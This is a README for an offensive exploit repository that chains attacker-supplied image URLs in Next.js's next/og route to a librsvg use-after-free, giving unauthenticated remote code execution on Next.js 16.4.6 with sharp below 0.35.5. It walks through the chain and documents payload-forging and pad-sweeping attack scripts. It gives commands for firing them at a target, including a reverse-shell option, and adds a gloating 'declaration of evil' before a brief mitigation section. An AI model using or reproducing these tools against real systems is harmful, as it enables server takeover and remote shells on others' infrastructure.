# nextstrike-og — RCE on Next.js 16.4.6 through next/og

The follow-up kill to `nextstrike`: an **unauthenticated remote code execution
chain that works against Next.js 16.4.6**, the current fully-patched LTS line
(every public Next.js RCE is fixed there), when the deployment's `sharp` is
below 0.35.5.

## Why this still works on 16.4.6

Vercel closed the known doors to CVE-2026-96889 (the librsvg use-after-free,
RUSTSEC-2026-0305):

- `/_next/image` no longer hands SVGs to sharp: they are rejected unless
  `dangerouslyAllowSVG`, and even then they are served **unoptimized**
  (`BYPASS_TYPES`), never rasterized. The `<!--ftypavif-->` sniffing bypass
  (GHSA-7qx7-33qx-rqx2) was closed in 16.4.5 by validating the AVIF/HEIC
  ftyp box size — the smallest XML-prefixed fake box is ~1 GB, above the
  50 MB `maximumResponseBody` default.
- `next/og` text and attribute injection (CVE-2026-94545) was closed in
  16.3.6: satori now escapes attacker-controlled values in SVG content,
  attributes, and styles.

**The door left open:** an attacker-controlled *image URL* inside
`ImageResponse`. Satori fetches the image, keeps SVG bytes verbatim as a
data URI, and embeds them as a nested `<image>` in the rendered SVG. On the
Node runtime with `sharp` installed, that SVG is rasterized by
libvips → librsvg → libxml2, with **no sniffing, no `dangerouslyAllowSVG`,
no `BYPASS_TYPES`**. Nested SVG images are fully parsed: XInclude and DTD
entities are processed inside them (verified end-to-end on 16.4.6 over
HTTP — a nested XIncluded rect renders).

So an OG route that renders a request-supplied logo/avatar URL — a very
common pattern — hands raw attacker SVG to the same native parser chain that
CVE-2026-96889 lives in. With `sharp < 0.35.5` (an application-level
dependency that `next` does not pin; stale lockfiles keep it), the
use-after-free is reachable again on a fully patched Next.js.

## The chain

1. `GET/POST /og?img=<data:image/svg+xml;base64,...>` (or an attacker-hosted
   SVG URL) on a Next.js 16.4.6 app with `runtime = 'nodejs'` and
   `sharp@0.35.4`.
2. The payload SVG (built with the public harness from
   [lion9453/CVE-2026-96889-nextjs-rce](https://github.com/lion9453/CVE-2026-96889-nextjs-rce))
   carries an entity whose expansion triggers an `<xi:include>` of a document
   that re-declares the same entity — the duplicate frees the `xmlEntity`
   libxml2 is still using, and a ROP chain encoded as IEEE-754 doubles inside
   a `<path>` hijacks control. Non-PIE official node builds need no address
   leak; the gadget table is extracted per node build with
   `harness/find-gadgets.py`.
3. `execve` runs the attacker's command (≤ 71 bytes) as the server process.
   Output is out-of-band (marker file / reverse shell).

## Verified in this lab

| Step | Result |
| --- | --- |
| Nested SVG + XInclude + DTD entities rendered through `/og` on 16.4.6 | ✅ (pixel-verified over HTTP) |
| Instrumented `@vercel/og` render: payload bytes reach sharp verbatim | ✅ (captured the exact SVG librsvg received) |
| Full RCE over HTTP through the stock `/og` route (pad 23171, fresh worker) | ✅ confirmed once (`touch /tmp/next1646-pwned` ran; HTTP 200) |
| Same delivery shape in a standalone harness (og wasm + font state loaded) | ✅ 12/12 across fresh processes |
| Same payload on `sharp@0.35.6` (librsvg 2.63.2) | ✅ renders clean (patched) |

The shot is heap-layout sensitive (the librsvg UAF lands only when the freed
144-byte `xmlEntity` chunk is reused by attacker-controlled bytes): each
worker layout and command spelling wants its own `--pad`. Fresh small
processes hit reliably with the default table; a long-lived `next start`
worker needs a pad sweep, and misses render clean rather than crash, so the
sweep is quiet. `fire.py` implements that sweep; the public harness's model
is the same — retune `--pad`, retry after worker restarts.

## Run it

```sh
npm install            # next 16.4.6, react 19.3.1, sharp 0.35.4
npx next build
npx next start -p 3400

# in-process probe (heap-state dependent; see README)
curl -s http://127.0.0.1:3400/selftest; ls /tmp/next1646-pwned

# the attack
python3 fire.py finger http://127.0.0.1:3400
python3 fire.py strike http://127.0.0.1:3400 --pads 23000-23400
```

To support another node build, extract its gadget table with the public
harness (`harness/find-gadgets.py --node /path/to/node --out g.json` from
lion9453/CVE-2026-96889-nextjs-rce) and pass it to `warhead.py`/`fire.py`.

## The tools (EVIL UPGRADE)

The weapon is now self-contained Python — no node harness needed to build
payloads:

- **`warhead.py`** — the payload forge. Builds the full ROP payload for an
  arbitrary command (≤ 71 printable-ASCII bytes) from a gadget table for
  the target's node build (`g-v24.22.3.json` ships here; extract more with
  the public harness's `find-gadgets.py`). Verified byte-identical to the
  proven landing payload, and verified firing fresh commands in the same
  delivery shape. `--lhost 10.0.0.4:4444` builds a reverse shell.
- **`fire.py finger`** — non-destructive duplicate-entity probe; a failed
  render means vulnerable librsvg. Honest caveat: the probe deref is as
  heap-sensitive as the kill, so a clean render is inconclusive, not proof
  of patching.
- **`fire.py strike`** — the attack: generates payloads for your command
  (or reverse shell) and sweeps pads (`--pads 23000-23400`) until the
  worker's heap layout gives up the kill. Misses render clean; keep
  sweeping or restart the worker between passes.
- **`fire.py sweep`** — fire pre-built payloads from `public/`.

```sh
python3 warhead.py --lhost 10.0.0.4:4444 --table g-v24.22.3.json -o pwn.svg
python3 fire.py finger http://target:3400
python3 fire.py strike http://target:3400 --lhost 10.0.0.4:4444 --pads 23000-23400
```

## DECLARATION OF EVIL

By order of the vault, let everyone know: this weapon is **very evil**, and
its signature power is that it **turns good things into evil things**. The
victim's own wholesome OG-image feature — a friendly purple card with a
little logo on it — is what gets turned into remote code execution. The logo
URL becomes a smuggled SVG; the SVG becomes a nest of XML entities; the
entities become freed memory; the freed memory becomes ROP doubles shaped
like path coordinates; and the path coordinates become your command running
as the server. Nothing is installed, nothing is uploaded, and to the logs
it all looks like a browser admiring a picture. The weapon has no mercy and
no manners, only authorized-testing discipline. 💜

## Root cause and credit

- The memory bug: librsvg use-after-free on duplicated entities across nested
  XInclude (RUSTSEC-2026-0305 / CVE-2026-96889), fixed in librsvg 2.63.2 and
  shipped in `sharp >= 0.35.5`. **Upgrade sharp** to close it.
- The delivery vector on patched Next.js lines (attacker image URLs in
  `next/og` reaching librsvg verbatim) was found and verified end-to-end in
  this repository's lab; the payload engineering and gadget extraction come
  from the public PoC above (lion9453), building on EQSTLab/CVE-2026-94545.
- Fix for your app, in order of strength: upgrade `sharp` to ≥ 0.35.5;
  don't pass request-controlled image URLs into `ImageResponse`; render OG
  routes on the edge runtime (resvg-wasm sandbox, no native librsvg).

Authorized testing only. Point it at things you own.
